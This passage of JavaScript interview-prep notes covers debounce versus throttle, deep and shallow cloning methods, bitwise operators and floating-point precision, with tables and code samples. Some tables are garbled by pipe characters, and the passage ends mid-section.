| Typing search box | Debounce  | Waits until user stops typing |
| Resizing window   | Debounce  | Fires once resize stops       |
| Scroll analytics  | Throttle  | Fires at intervals            |
| Button spam       | Throttle  | Limits to once per second     |
| API auto-save     | Debounce  | Saves after idle time         |

---

# 🧠 11. Rapid Fire (Interview Mode)

| Question                                          | Answer                                     |
| ------------------------------------------------- | ------------------------------------------ |
| What’s debounce?                                  | Delay function execution until inactivity  |
| What’s throttle?                                  | Limit function execution rate              |
| Does debounce run leading or trailing by default? | Trailing                                   |
| Which one runs periodically?                      | Throttle                                   |
| Which one cancels pending calls on new event?     | Debounce                                   |
| Can both use setTimeout internally?               | Yes                                        |
| Can you combine both?                             | Yes (debounce trailing + throttle leading) |
| Which is used for live search?                    | Debounce                                   |
| Which is used for scroll handler?                 | Throttle                                   |
| Are they higher-order functions?                  | Yes, they return new wrapped functions     |

---

# ⚡ 12. Quick Summary Table

| Feature          | Debounce                        | Throttle                      |
| ---------------- | ------------------------------- | ----------------------------- |
| Definition       | Executes after no further calls | Executes at fixed intervals   |
| Control          | Inactivity-based                | Frequency-based               |
| Cancel Behavior  | Resets timer                    | Ignores calls during cooldown |
| Mechanism        | `setTimeout()`                  | `Date.now()` or timer flag    |
| Use For          | Input events, resizing          | Scroll, drag, resize, clicks  |
| Default Behavior | Only last call fires            | Calls periodically            |
| Key Word         | “Wait until calm”               | “Execute steadily”            |

---

# 🧾 13. Visual Timeline Example

```
Event triggers every 100ms
----------------------------------------------
Debounce(500):
      ┌───────────────┐
Exec:                • (after 500ms idle)

Throttle(500):
      ┌───────────────┐
Exec: •     •     •     • (every 500ms)
```

---

# ⚙️ 14. Advanced Combined Pattern

Sometimes you want the first action immediately, then debounce the rest:

```js
function throttleDebounce(fn, delay) {
  let timer, shouldWait = false
  return function(...args) {
    if (!shouldWait) {
      fn.apply(this, args) // leading
      shouldWait = true
    }
    clearTimeout(timer)
    timer = setTimeout(() => {
      shouldWait = false
    }, delay)
  }
}
```

Used for **dragging, resizing, or live analytics**.

---

# 🧠 15. Final Comparison Snapshot

| Concept                  | Debounce     | Throttle                    |
| ------------------------ | ------------ | --------------------------- |
| Fires after quiet period | ✅            | ❌                           |
| Fires regularly          | ❌            | ✅                           |
| Reset on each event      | ✅            | ❌                           |
| Common API calls         | Search input | Scroll listener             |
| Implementation           | `setTimeout` | `timestamp` or `setTimeout` |
| Typical Delay            | 300–600ms    | 100–200ms                   |
| CPU Load                 | Very low     | Controlled                  |
| Accuracy                 | Latest state | Real-time stream            |

---

# ⚡ Final Takeaway

✅ **Debounce** — Waits for silence
✅ **Throttle** — Controls frequency
✅ Both → Prevent function storms, save CPU, and improve UX

**Quick Rule:**

> “Use *debounce* when you want the **final action**.
> Use *throttle* when you want **continuous updates** at a fixed rate.”

---

# JavaScript Deep Cloning Strategies (Complete, No Fluff)

---

## 1) Definitions

* **Shallow clone:** Copies top-level fields; nested objects keep the same references.
* **Deep clone:** Recursively copies nested structures so mutations don’t affect the source.
* **Structural sharing:** Copy-on-write: reuse unchanged subtrees (immutable patterns).

---

## 2) Why Deep Clone Is Tricky

Correct cloning must handle:

* **Cycles & shared references**
* **Built-ins:** `Date`, `RegExp`, `Map`, `Set`, typed arrays, `ArrayBuffer`, `URL`, `Blob`, etc.
* **Property descriptors:** `writable`, `enumerable`, `configurable`
* **Accessors:** getters/setters
* **Symbol keys**, non-enumerables, sparse arrays
* **Prototype & class instances**
* **Non-cloneables:** functions, DOM nodes

---

## 3) The Short Answers

* **Modern default:** `structuredClone(value)` → fast, cycle-safe, handles most built-ins, supports transferables. Doesn’t clone functions or DOM, and discards custom class prototypes. ([MDN Web Docs][1])
* **Legacy hack:** `JSON.parse(JSON.stringify(obj))` → loses types, drops `undefined`, `Infinity`, `NaN`, functions, `Map/Set`, `Date/RegExp`, and breaks on cycles. Avoid. ([zenduty.com][2])
* **Library:** `lodash.cloneDeep` → broad support for common types, no DOM/functions, loosely based on structured clone. ([lodash.com][3])
* **Custom:** Write a recursive copier with a `WeakMap` for cycles when you need prototype/descriptors control.

---

## 4) What Each Method Handles

| Capability                        | `structuredClone`         | `JSON stringify/parse` | `_.cloneDeep`        |
| --------------------------------- | ------------------------- | ---------------------- | -------------------- |
| Cycles                            | ✅                         | ❌                      | ✅                    |
| `Date`, `RegExp`                  | ✅                         | ❌                      | ✅                    |
| `Map`/`Set`                       | ✅                         | ❌                      | ✅                    |
| Typed arrays/ArrayBuffer          | ✅ (transferable)          | ❌                      | ✅                    |
| Preserves `NaN`, `-0`, `Infinity` | ✅                         | ❌                      | ✅                    |
| Functions                         | ❌ (throws)                | ❌                      | ❌                    |
| DOM nodes                         | ❌                         | ❌                      | ❌                    |
| Property descriptors              | Partially; not guaranteed | ❌                      | Partially            |
| Custom class prototype            | Discarded → plain object  | ❌                      | Usually plain object |
| Transferables (zero-copy)         | ✅ with transfer list      | ❌                      | ❌                    |
| ([MDN Web Docs][1])               |                           |                        |                      |

> Note on `Error` objects: modern engines tend to clone them; behavior historically varied. Verify in your target runtime. ([MDN Web Docs][4])

---

## 5) `structuredClone` Essentials

### Basic

```js
const copy = structuredClone(source)
```

### With transferables (moves underlying memory)

```js
const buf = new ArrayBuffer(1024)
const copy = structuredClone({ buf }, { transfer: [buf] })
```

([MDN Web Docs][5])

**Pros:** Fast, cycle-safe, supports many types.
**Cons:** No functions/DOM; drops custom prototypes; limited descriptor fidelity. ([web.dev][6])

---

## 6) When `structuredClone` Fails

* Objects with functions
* Instances where you must **preserve class prototype & methods**
* Need to **preserve getters/setters** or custom descriptors
* DOM trees

Pick a custom cloner (below) or a targeted serializer.

---

## 7) Custom Deep Clone (Production-lean)

* Preserves cycles via `WeakMap`
* Preserves prototype for plain/custom objects
* Copies property descriptors (including Symbols & non-enumerables)
* Handles `Date`, `RegExp`, `Map`, `Set`, typed arrays, `ArrayBuffer`
* Functions copied **by reference** (not cloned)
* No comments, as requested

```js
function deepClone(value, seen = new WeakMap()) {
  if (typeof value !== 'object' || value === null) return value
  if (seen.has(value)) return seen.get(value)

  const tag = Object.prototype.toString.call(value)

  if (tag === '[object Date]') return new Date(value.getTime())
  if (tag === '[object RegExp]') return new RegExp(value.source, value.flags)
  if (tag === '[object Map]') {
    const m = new Map()
    seen.set(value, m)
    value.forEach((v, k) => m.set(deepClone(k, seen), deepClone(v, seen)))
    return m
  }
  if (tag === '[object Set]') {
    const s = new Set()
    seen.set(value, s)
    value.forEach(v => s.add(deepClone(v, seen)))
    return s
  }
  if (ArrayBuffer.isView(value)) {
    return new value.constructor(value)
  }
  if (tag === '[object ArrayBuffer]') {
    return value.slice(0)
  }

  const proto = Object.getPrototypeOf(value)
  const out = Array.isArray(value) ? [] : Object.create(proto)
  seen.set(value, out)

  const keys = Reflect.ownKeys(value)
  for (const key of keys) {
    const desc = Object.getOwnPropertyDescriptor(value, key)
    if ('value' in desc) desc.value = deepClone(desc.value, seen)
    Object.defineProperty(out, key, desc)
  }
  return out
}
```

---

## 8) JSON Clone (Only for Plain Data)

```js
const clone = JSON.parse(JSON.stringify(plain))
```

Use only for pure data objects that serialize cleanly. Known losses: types (`Date`, `Set`, `Map`), special numbers, `undefined`, functions; crashes on cycles. ([zenduty.com][2])

---

## 9) Library Option

```js
import cloneDeep from 'lodash/cloneDeep'
const copy = cloneDeep(value)
```

Solid baseline for apps that already ship Lodash. Still won’t clone functions/DOM; class prototypes not preserved. ([lodash.com][3])

---

## 10) Performance Reality

* `structuredClone` is native and fast for large graphs, especially with transferables. ([MDN Web Docs][5])
* JSON is fast but lossy and breaks on cycles.
* Custom cloners are slower than native; performance depends on your cases and feature set.

Rule of thumb:

* App data structures → `structuredClone`
* Need prototype/descriptors → custom
* Legacy/quick fix → Lodash

---

## 11) Edge Cases & Gotchas

* **Shared references:** Ensure the clone keeps distinct but consistent identities for multiple references to the same source object; use `WeakMap` memoization.
* **Sparse arrays:** Preserve holes; descriptor-based copy does.
* **Symbol keys & non-enumerables:** Use `Reflect.ownKeys` + defineProperty to preserve them.
* **Accessors:** Descriptor copy preserves getters/setters references; their closures still point to original lexical scope.
* **Custom classes:** `structuredClone` returns plain objects; methods are lost. ([web.dev][6])
* **Functions:** Not cloneable; copy by reference or rehydrate from source code at your own risk.
* **DOM:** Use `node.cloneNode(true)` for DOM trees (attributes/events not auto-preserved).
* **Transferables:** If you transfer `ArrayBuffer`, the source buffer becomes neutered. ([MDN Web Docs][7])

---

## 12) Decision Matrix

| Need                                         | Choose                               |
| -------------------------------------------- | ------------------------------------ |
| Correctness for most JS types, cycles, speed | `structuredClone`                    |
| Preserve prototypes/descriptors              | Custom cloner                        |
| Quick, battle-tested utility                 | `_.cloneDeep`                        |
| Pure JSON payloads                           | JSON round-trip                      |
| Move binary data across threads              | `structuredClone` with transfer list |

---

## 13) Rapid-Fire Q&A

1. **Does `structuredClone` handle cycles?** Yes. ([MDN Web Docs][8])
2. **Does it clone functions?** No, throws `DataCloneError`. ([web.dev][6])
3. **Will a class instance keep methods with `structuredClone`?** No, prototype discarded. ([web.dev][6])
4. **What’s the JSON method’s biggest flaw?** Type loss and no cycles. ([zenduty.com][2])
5. **How do you preserve symbol keys and non-enumerables?** `Reflect.ownKeys` + `Object.getOwnPropertyDescriptor` + `defineProperty`.
6. **How to keep shared references consistent?** Memoize with `WeakMap`.
7. **Can you zero-copy buffers?** Yes, via transfer list in `structuredClone`. ([MDN Web Docs][5])
8. **Does Lodash clone DOM or functions?** No. ([lodash.com][3])
9. **How to clone a DOM subtree?** `node.cloneNode(true)`.
10. **Why not always custom?** Complexity, perf, edge cases; native is faster and safer for most needs. ([MDN Web Docs][1])

---

## 14) Minimal API Cheatsheet

```js
structuredClone(obj)
structuredClone(obj, { transfer: [arrayBuffer] })
JSON.parse(JSON.stringify(data))
import cloneDeep from 'lodash/cloneDeep'
const out = cloneDeep(x)
const domCopy = node.cloneNode(true)
```

---



#  Deep vs Shallow Copy & JSON/StructuredClone Pitfalls

## 1) Definitions that matter

* **Shallow copy:** duplicates the **container**, but nested objects/arrays remain the **same references**.
* **Deep copy:** duplicates **recursively**, producing **independent** structures at every depth.

---

## 2) Shallow copy — what actually gets cloned

### Fast ways (one level only)

* Objects: `{ ...obj }`, `Object.assign({}, obj)`
* Arrays: `arr.slice()`, `[...arr]`, `Array.from(arr)`, `arr.concat([])`

### Non-obvious behavior

* **Only own, enumerable properties** are copied.
* **Getters** are **invoked**, and their **values** are copied as plain data (accessor descriptors lost).
* **Property descriptors** (writable/configurable/enumerable) are **reset** to defaults.
* **Prototype** is **not** copied.
* **Symbol keys:** copied if enumerable (`Object.assign` and object spread both copy enumerable string & symbol keys).
* **Sparse arrays:**

  * `slice` preserves holes.
  * `spread` materializes holes as `undefined`.

### Examples (no inline comments)

```js
const o = { a: 1, nested: { x: 1 } };
const s1 = { ...o };
const s2 = Object.assign({}, o);

const a = [ , , 3 ];
const a1 = a.slice();
const a2 = [...a];
```

---

## 3) Deep copy — correct ways and caveats

### A) `structuredClone(value)` (modern, safest built-in)

* Deeply clones: plain objects, arrays, `Map`, `Set`, `Date`, `RegExp`, `ArrayBuffer`, typed arrays, `DataView`, `Error`, `URL`, etc.
* Handles circular references.
* Optional **transfer** for zero-copy moves of buffers.

```js
const deep = structuredClone(value);
const moved = structuredClone(buf, { transfer: [buf] });
```

**Limits**

* Functions, DOM nodes, and many host objects are not cloneable.
* Custom class instances lose behavior/prototype semantics; expect plain-data results or a `DataCloneError` when non-cloneables are encountered.
* Accessors are realized to current values; descriptor/getter/setter semantics are not preserved.

### B) JSON trick — legacy, brittle, interview favorite

```js
const deep = JSON.parse(JSON.stringify(value));
```

**What breaks**

* `undefined` properties disappear.
* `Symbol` keys/values disappear.
* Functions disappear.
* `Date` becomes string.
* `RegExp` becomes `{}`.
* `NaN`, `Infinity`, `-Infinity` become `null`.
* `BigInt` throws `TypeError`.
* Circular references throw.

### C) Manual recursive clone — when you need control

* Write a visitor that:

  * Preserves prototypes and descriptors.
  * Handles Maps/Sets/TypedArrays/Date/RegExp.
  * Detects cycles with a `WeakMap`.

```js
function deepClone(x, seen = new WeakMap()) {
  if (x === null || typeof x !== 'object') return x;
  if (seen.has(x)) return seen.get(x);

  if (x instanceof Date) return new Date(x.getTime());
  if (x instanceof RegExp) return new RegExp(x.source, x.flags);
  if (x instanceof Map) {
    const m = new Map(); seen.set(x, m);
    x.forEach((v, k) => m.set(deepClone(k, seen), deepClone(v, seen)));
    return m;
  }
  if (x instanceof Set) {
    const s = new Set(); seen.set(x, s);
    x.forEach(v => s.add(deepClone(v, seen)));
    return s;
  }
  if (ArrayBuffer.isView(x)) return new x.constructor(x);
  if (x instanceof ArrayBuffer) return x.slice(0);

  const proto = Object.getPrototypeOf(x);
  const out = Object.create(proto);
  seen.set(x, out);
  const descs = Object.getOwnPropertyDescriptors(x);
  for (const [k, d] of Object.entries(descs)) {
    if ('value' in d) d.value = deepClone(d.value, seen);
    Object.defineProperty(out, k, d);
  }
  const syms = Object.getOwnPropertySymbols(x);
  for (const s of syms) {
    const d = Object.getOwnPropertyDescriptor(x, s);
    if ('value' in d) d.value = deepClone(d.value, seen);
    Object.defineProperty(out, s, d);
  }
  return out;
}
```

* This preserves prototype, descriptors, symbols, and handles cycles and common built-ins.

---

## 4) StructuredClone vs JSON vs Manual — when to use what

| Need                                                                                                 | Use                                     |
| ---------------------------------------------------------------------------------------------------- | --------------------------------------- |
| Safe deep clone of typical data (arrays, objects, Map/Set, Date, TypedArrays), circular refs         | `structuredClone`                       |
| Old environments without `structuredClone`, data is JSON-only, no cycles, don’t care about Dates/NaN | JSON trick                              |
| Preserve prototype/descriptor/getters, custom classes, exotic built-ins, exact behavior control      | Manual deep clone (or a proven library) |

---

## 5) Prototype, descriptors, and getters/setters (the silent foot-guns)

* Spread/`Object.assign`:

  * Drop prototype.
  * Invoke getters, copy their current values.
  * Produce plain data properties with default descriptors.
* To **shallow-clone while preserving prototype and descriptors**:

```js
const clone = Object.create(
  Object.getPrototypeOf(src),
  Object.getOwnPropertyDescriptors(src)
);
```

* That is still shallow; recurse to make it deep (as in the manual clone).

---

## 6) Maps, Sets, Buffers — do it right

```js
const m1 = new Map([['k', {x:1}]]);
const m2 = structuredClone(m1);

const s1 = new Set([{x:1}]);
const s2 = structuredClone(s1);

const u8 = new Uint8Array([1,2,3]);
const u8b = structuredClone(u8);

const buf = new ArrayBuffer(8);
const moved = structuredClone(buf, { transfer: [buf] });
```

* JSON fails on all of these.
* Manual clone must treat each type explicitly.

---

## 7) Circular references

```js
const a = { };
a.self = a;
const ok = structuredClone(a);
```

* JSON blows up here.
* Manual deep clone must track visited objects.

---

## 8) Arrays and holes

```js
const sparse = Array(3);
const viaSlice = sparse.slice();
const viaSpread = [...sparse];
```

* `slice` keeps holes.
* `spread` materializes them as `undefined`.

---

## 9) React reality check

* For state updates, **shallow** copies are enough if you only replace the branch you changed.
* If you mutate nested data and only shallow-copy the root, unchanged nested references will still point to mutated data; either deep copy that branch or normalize state.

---

## 10) Rapid-fire (tight answers)

* Spread deep or shallow? **Shallow.**
* JSON pitfalls? **Drops `undefined`/`Symbol`/functions, breaks `Date`, `NaN`→`null`, no cycles, `BigInt` throws.**
* Best modern deep clone? **`structuredClone`** (when available).
* Preserve prototype/descriptors? **Use `getOwnPropertyDescriptors` + `Object.create` (and recurse).**
* Clone Map/Set? **`structuredClone` or explicit rebuild.**
* Transfer buffers? **`structuredClone(value, { transfer: [...] })`.**

---

## 11) Cheat sheet

| Method               | Depth    | Preserves proto/descriptors | Handles Map/Set/Date/Typed | Functions | Cycles |
| -------------------- | -------- | --------------------------- | -------------------------- | --------- | ------ |
| Spread / Assign      | Shallow  | No                          | No                         | N/A       | N/A    |
| JSON stringify/parse | Deep-ish | No                          | No                         | Drops     | ❌      |
| structuredClone      | Deep     | No                          | Yes                        | ❌         | ✅      |
| Manual deep clone    | Deep     | **Yes (if coded)**          | **Yes (if coded)**         | Optional  | ✅      |



# **JavaScript: Bitwise Operations (Full Breakdown, Zero Sugar)**

---

## **1. Core Definition**

Bitwise operators perform **operations directly on the binary representation** (bits) of **32-bit integers** in JavaScript.

> Every bitwise operation first **converts numbers to 32-bit signed integers**, performs the operation, then converts back to a JavaScript `Number`.

### **Key Rule**

All bitwise ops operate on **signed 32-bit integers**
→ Results always between **−2³¹** and **2³¹ − 1**
→ Floating points, BigInts, etc. get truncated.

```js
5 | 0; // 5
5.9 | 0; // 5 → float to int
```

---

## **2. List of Bitwise Operators**

| Operator              | Symbol | Meaning                                    | Example           | Binary Result                      |    |       |                  |
| --------------------- | ------ | ------------------------------------------ | ----------------- | ---------------------------------- | -- | ----- | ---------------- |
| AND                   | `&`    | 1 if both bits are 1                       | `5 & 3`           | `0101 & 0011 = 0001 (1)`           |    |       |                  |
| OR                    | `      | `                                          | 1 if any bit is 1 | `5                                 | 3` | `0101 | 0011 = 0111 (7)` |
| XOR                   | `^`    | 1 if bits differ                           | `5 ^ 3`           | `0101 ^ 0011 = 0110 (6)`           |    |       |                  |
| NOT                   | `~`    | Flips all bits                             | `~5`              | `~00000101 = 11111010 (-6)`        |    |       |                  |
| LEFT SHIFT            | `<<`   | Shifts bits left (fills with 0)            | `5 << 1`          | `0101 → 1010 (10)`                 |    |       |                  |
| RIGHT SHIFT (signed)  | `>>`   | Shifts bits right, fills MSB with sign bit | `-8 >> 1`         | `11111000 → 11111100 (-4)`         |    |       |                  |
| ZERO-FILL RIGHT SHIFT | `>>>`  | Shifts right, fills with 0                 | `-8 >>> 1`        | `11111000 → 01111100 (2147483644)` |    |       |                  |

---

## **3. Conversion Rule (ToInt32)**

Before bitwise ops:

1. JS converts the operand to **Number**
2. Truncates fractional parts
3. Converts to **32-bit signed integer**
4. Performs operation
5. Converts back to Number

Example:

```js
(5.9 | 0) === 5; // true
(5.9 & 7.1) === 5; // true
```

---

## **4. Bitwise AND `&`**

* 1 if **both bits** are 1.

```js
5 & 3;
// 0101
// 0011
// ----
// 0001 -> 1
```

**Use cases:**

* Masking bits
* Checking flags

```js
const FLAG_A = 1;  // 0001
const FLAG_B = 2;  // 0010
let status = 3;    // both flags
(status & FLAG_A) !== 0; // true
```

---

## **5. Bitwise OR `|`**

* 1 if **either bit** is 1.

```js
5 | 3;
// 0101
// 0011
// ----
// 0111 -> 7
```

**Use case:**

* Combining flags

```js
let flags = FLAG_A | FLAG_B; // set both
```

---

## **6. Bitwise XOR `^`**

* 1 if **bits differ**.

```js
5 ^ 3;
// 0101
// 0011
// ----
// 0110 -> 6
```

**Use cases:**

* Toggle bits
* Swapping values without temp variable:

```js
let a = 5, b = 3;
a = a ^ b;
b = a ^ b;
a = a ^ b;
// a = 3, b = 5
```

---

## **7. Bitwise NOT `~`**

* Flips all bits (1 → 0, 0 → 1)
* Equivalent to `-(x + 1)`

```js
~5; // -6
~0; // -1
```

**Use case:**

* Fast `Math.floor` replacement for positives:

```js
~~5.8; // 5
```

---

## **8. Left Shift `<<`**

Moves bits left, fills with 0.
Equivalent to multiplying by `2^n`.

```js
5 << 1; // 10
3 << 2; // 12
```

**Example:**

```js
1 << 4; // 16  (binary 0001 → 10000)
```

⚠️ Only keeps **lower 32 bits** — overflows wrap around:

```js
1 << 31; // -2147483648
1 << 32; // 1 (wrapped)
```

---

## **9. Signed Right Shift `>>`**

Moves bits right, fills leftmost bit (sign bit).
Equivalent to dividing by `2^n` and flooring for negatives.

```js
8 >> 1;   // 4
-8 >> 1;  // -4
```

---

## **10. Unsigned Right Shift `>>>`**

Moves bits right, **fills with 0** (ignores sign bit).
Converts result to **unsigned 32-bit integer** (range 0 → 2³²−1).

```js
-1 >>> 0; // 4294967295
-8 >>> 1; // 2147483644
```

---

## **11. Zero-fill Trick for Unsigned Conversion**

Convert any Number to **unsigned 32-bit integer**:

```js
const unsigned = num >>> 0;
```

```js
(-5) >>> 0; // 4294967291
```

---

## **12. Bit Masking**

To isolate specific bits.

Example:
Extract the **lower 8 bits** of a number:

```js
const x = 0b1010110010101010;
const lower8 = x & 0xFF; // 0xAA
```

---

## **13. Checking If a Number Is Even or Odd**

```js
n & 1 ? 'odd' : 'even';
```

---

## **14. Set, Clear, Toggle Specific Bit**

| Action       | Expression             | Meaning                      |                   |
| ------------ | ---------------------- | ---------------------------- | ----------------- |
| Set bit n    | `x                     | = (1 << n)`                  | Forces bit n to 1 |
| Clear bit n  | `x &= ~(1 << n)`       | Forces bit n to 0            |                   |
| Toggle bit n | `x ^= (1 << n)`        | Flips bit n                  |                   |
| Check bit n  | `(x & (1 << n)) !== 0` | Returns true if bit n is set |                   |

Example:

```js
let x = 0b0101; // 5
x |= (1 << 2);  // set bit 2 → 0b1101 = 13
x &= ~(1 << 0); // clear bit 0 → 0b1100 = 12
x ^= (1 << 1);  // toggle bit 1 → 0b1110 = 14
```

---

## **15. Combining Flags**

```js
const READ = 1;  // 001
const WRITE = 2; // 010
const EXEC = 4;  // 100

let perms = READ | WRITE; // 011
(perms & EXEC) ? "exec allowed" : "no exec";
```

---

## **16. Bit Counting (Hamming Weight)**

Count number of 1 bits:

```js
function countBits(n) {
  n >>>= 0; // ensure unsigned
  let count = 0;
  while (n) {
    count += n & 1;
    n >>= 1;
  }
  return count;
}
countBits(13); // 3 (1101)
```

---

## **17. Bitwise Tricks**

| Trick         | Description               | Example        |
| ------------- | ------------------------- | -------------- |
| `x & (x - 1)` | Clears lowest set bit     | `12 & 11 → 8`  |
| `x & -x`      | Isolates lowest set bit   | `12 & -12 → 4` |
| `~x + 1`      | Two’s complement (negate) | `~5 + 1 → -5`  |
| `x << n`      | Multiply by 2ⁿ            | `3 << 2 → 12`  |
| `x >> n`      | Divide by 2ⁿ              | `12 >> 2 → 3`  |

---

## **18. Bitwise with Colors / Pixels Example**

Combine RGB → 32-bit integer:

```js
const r = 255, g = 128, b = 64;
const color = (r << 16) | (g << 8) | b; // 0xFF8040
```

Extract components:

```js
const red = (color >> 16) & 0xFF;
const green = (color >> 8) & 0xFF;
const blue = color & 0xFF;
```

---

## **19. Binary Utilities**

### Convert Number to Binary String

```js
(13).toString(2); // "1101"
```

### Pad Binary

```js
(5).toString(2).padStart(8, "0"); // "00000101"
```

---

## **20. Edge Cases**

| Case                                | Explanation            | Example                 |
| ----------------------------------- | ---------------------- | ----------------------- |
| Bitwise ops truncate to 32-bit      | Fractional → truncated | `5.9 & 1 → 1`           |
| Negative numbers use 2’s complement | `-1 = 11111111...`     | `~(-1) = 0`             |
| `>>>` converts signed → unsigned    | Returns large positive | `-1 >>> 0 = 4294967295` |
| `<< 31` flips sign bit              | Overflow               | `1 << 31 = -2147483648` |

---

## **21. BigInt Bitwise Operations**

As of ES2020, bitwise operators **don’t work on BigInt**, except **logical NOT (~)** which throws error.
BigInts use **separate logical operations** (`&`, `|`, `^`, `~`, `<<`, `>>`) but must have **BigInt operands**.

```js
5n & 3n; // 1n
5n | 3n; // 7n
5n ^ 3n; // 6n
~5n;     // -6n
```

---

## **22. Bitwise vs Logical Operators**

| Operator Type   | Symbol | Works On | Returns       | Example                 |               |        |   |               |
| --------------- | ------ | -------- | ------------- | ----------------------- | ------------- | ------ | - | ------------- |
| **Bitwise AND** | `&`    | Integers | Integer       | `5 & 3 → 1`             |               |        |   |               |
| **Logical AND** | `&&`   | Any      | Boolean/value | `true && false → false` |               |        |   |               |
| **Bitwise OR**  | `      | `        | Integers      | Integer                 | `5            | 3 → 7` |   |               |
| **Logical OR**  | `      |          | `             | Any                     | Boolean/value | `true  |   | false → true` |

---

## **23. Rapid-Fire Interview Questions**

### **Basics**

1. What are bitwise operators in JS?
2. Why does JS use 32-bit integers for bitwise ops?
3. What’s the difference between `>>` and `>>>`?
4. What does `~x` equal mathematically?
5. What’s `1 << 5` equal to?

---

### **Intermediate**

6. How to check if a number is even using bitwise?
7. How to set or clear a specific bit?
8. How do you toggle a flag using XOR?
9. Why does `(-1 >>> 0)` produce a huge number?
10. How to isolate the lowest set bit?

---

### **Advanced**

11. What’s the binary difference between `~x` and `-x`?
12. How to swap two variables using XOR?
13. Why is `>>>` needed in JS when C doesn’t?
14. What’s the use of bit masking in graphics or networking?
15. How does two’s complement representation make signed shifting consistent?

---

## **24. Visualization Example**

```
Number:  13
Binary : 00000000 00000000 00000000 00001101

13 << 1  -> 00000000 00000000 00000000 00011010 (26)
13 >> 1  -> 00000000 00000000 00000000 00000110 (6)
~13      -> 11111111 11111111 11111111 11110010 (-14)
```

---

## **25. Summary Table**

| Operator | Name                 | Example    | Result       | Meaning                  |     |              |
| -------- | -------------------- | ---------- | ------------ | ------------------------ | --- | ------------ |
| `&`      | AND                  | `5 & 3`    | `1`          | Both bits 1              |     |              |
| `        | `                    | OR         | `5           | 3`                       | `7` | Either bit 1 |
| `^`      | XOR                  | `5 ^ 3`    | `6`          | Bits differ              |     |              |
| `~`      | NOT                  | `~5`       | `-6`         | Flip bits                |     |              |
| `<<`     | Left Shift           | `5 << 1`   | `10`         | Multiply by 2            |     |              |
| `>>`     | Signed Right Shift   | `-8 >> 1`  | `-4`         | Divide by 2 (keeps sign) |     |              |
| `>>>`    | Unsigned Right Shift | `-8 >>> 1` | `2147483644` | Divide by 2 (fills 0s)   |     |              |

---

## **26. One-Line Summary**

> **Bitwise ops = direct binary manipulation.**
> They’re fast, precise, 32-bit only, and essential for flags, masks, and performance-critical low-level logic.


# **JavaScript: Floating-Point Precision Issues (Full Deep Dive)**

---

## **1. The Core of the Problem**

JavaScript uses the **IEEE-754 double-precision floating-point format** (64 bits) for all numbers — integers, decimals, everything.

This format cannot represent all decimal fractions exactly (because it’s **base-2 binary**, not base-10 decimal).

> ⚙️ Every number in JS = 64-bit binary float → `sign (1 bit)` + `exponent (11 bits)` + `fraction (52 bits)`

Result:
Certain decimal numbers **cannot be represented exactly**, leading to **rounding errors**, especially with arithmetic involving decimals.

---

## **2. Binary Representation Breakdown**

Example:

```js
0.1
```

In binary =

```
0.0001100110011001100110011001100110011... (repeating infinitely)
```

It never ends, so the engine **cuts it off after 52 bits** (fractional precision), introducing an unavoidable rounding error.

---

## **3. Classic Example**

```js
0.1 + 0.2; // 0.30000000000000004 ❌
```

### Why:

```
0.1 ≈ 0.10000000000000000555
0.2 ≈ 0.20000000000000001110
Sum  ≈ 0.30000000000000004441
```

Rounded and printed → `0.30000000000000004`

---

## **4. Floating-Point Range & Precision**

| Component           | Bits | Meaning                    |
| ------------------- | ---- | -------------------------- |
| Sign                | 1    | 0 = positive, 1 = negative |
| Exponent            | 11   | Determines magnitude       |
| Fraction (mantissa) | 52   | Determines precision       |

✅ Precision: ~15–17 decimal digits
✅ Range: 10⁻³²⁴ to 10³⁰⁸

---

## **5. Safe Integer Limit**

Because floats can’t store all integers beyond 2⁵³ precisely.

```js
Number.MAX_SAFE_INTEGER; // 9007199254740991
Number.MIN_SAFE_INTEGER; // -9007199254740991
```

Beyond that → rounding errors.

```js
9007199254740992 + 1 === 9007199254740992; // true ❌
```

Use **BigInt** for integers beyond this range.

---

## **6. Equality Comparison Trap**

Never compare floating-point results directly.

```js
0.1 + 0.2 === 0.3; // false
```

✅ Compare within a tolerance (epsilon):

```js
Math.abs((0.1 + 0.2) - 0.3) < Number.EPSILON; // true
```

---

## **7. What Is `Number.EPSILON`?**

`Number.EPSILON` ≈ **2⁻⁵²** ≈ `2.220446049250313e-16`

It’s the **smallest difference** between `1` and the next representable float.

Used to check **“approximate equality.”**

---

## **8. Arithmetic Gotchas**

| Expression  | Result                 |
| ----------- | ---------------------- |
| `0.1 + 0.2` | `0.30000000000000004`  |
| `0.3 - 0.2` | `0.09999999999999998`  |
| `1.0 - 0.9` | `0.09999999999999998`  |
| `1.2 * 10`  | `12.000000000000002`   |
| `0.1 * 0.1` | `0.010000000000000002` |
| `0.3 / 0.1` | `2.9999999999999996`   |

---

## **9. Rounding with `toFixed()`**

`toFixed(n)` formats to a fixed number of decimals (string output).

```js
(0.1 + 0.2).toFixed(2); // "0.30"
parseFloat((0.1 + 0.2).toFixed(2)); // 0.3
```

But beware — it returns **string**, not number.

---

## **10. Decimal Handling Libraries**

For financial or scientific precision, use **decimal libraries** that implement **arbitrary-precision decimal math**:

| Library          | Purpose                                  |
| ---------------- | ---------------------------------------- |
| **decimal.js**   | Arbitrary precision decimals             |
| **big.js**       | Lightweight decimal math                 |
| **bignumber.js** | High-precision float and integer support |

Example (decimal.js):

```js
new Decimal(0.1).plus(0.2).toString(); // "0.3"
```

---

## **11. Base-10 vs Base-2 Representation**

| Decimal (Base-10) | Binary (Approx) | Exact? |
| ----------------- | --------------- | ------ |
| 0.5               | 0.1             | ✅      |
| 0.25              | 0.01            | ✅      |
| 0.1               | 0.000110011...  | ❌      |
| 0.3               | 0.0100110011... | ❌      |
| 0.125             | 0.001           | ✅      |

Only fractions whose denominators are powers of **2** can be represented exactly.

---

## **12. Integer Math Seems Fine**

```js
1 + 2 === 3; // true
```

Until you use large values:

```js
9007199254740991 + 1; // 9007199254740992
9007199254740992 + 1; // 9007199254740992 ❌
```

---

## **13. Implicit Conversions**

Operations like `.toFixed()` or `JSON.stringify()` might **mask** the underlying precision loss.

```js
JSON.stringify({ x: 0.1 + 0.2 }); 
// {"x":0.30000000000000004}
```

→ The precision loss remains even if not displayed.

---

## **14. Multiplying for “Safe Decimal Math” (Temporary Fix)**

Multiply before dividing to handle fixed decimals.

```js
(0.1 * 10 + 0.2 * 10) / 10; // 0.3 ✅
```

But only works for a fixed known decimal scale — not universal.

---

## **15. Safe Comparisons**

Function for fuzzy equality:

```js
function nearlyEqual(a, b, epsilon = Number.EPSILON) {
  return Math.abs(a - b) < epsilon;
}

nearlyEqual(0.1 + 0.2, 0.3); // true
```

---

## **16. Floating-Point Rounding Errors Stack**

Repeated operations amplify the issue.

```js
